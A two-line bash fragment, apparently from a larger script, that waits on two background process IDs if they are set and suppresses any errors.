[[ -n "$ppid" ]] && wait "$ppid" 2>/dev/null || true
[[ -n "$qpid" ]] && wait "$qpid" 2>/dev/null || true
